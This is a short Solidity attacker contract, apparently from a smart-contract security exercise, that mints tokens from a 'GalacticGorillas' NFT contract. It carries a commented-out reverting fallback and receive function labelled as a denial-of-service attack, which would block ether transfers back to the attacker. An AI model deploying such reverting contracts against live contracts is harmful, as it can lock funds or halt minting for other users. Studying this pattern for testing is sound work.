
pragma solidity ^0.8.13;


import "./GalacticGorillas.sol";
contract GalacticGorillasAttack {
    constructor() payable {}
    function attack(address nftAddress) external {
        GalacticGorillas(nftAddress).mint{value: 5 ether}(5);
    }
    
    fallback() external payable {
        return;
        //revert("DoS Attack: Reverting fallback");
    }
    /*
    
    function receive() external payable {

        revert("DoS Attack: Reverting fallback Receive");
    }
    */
}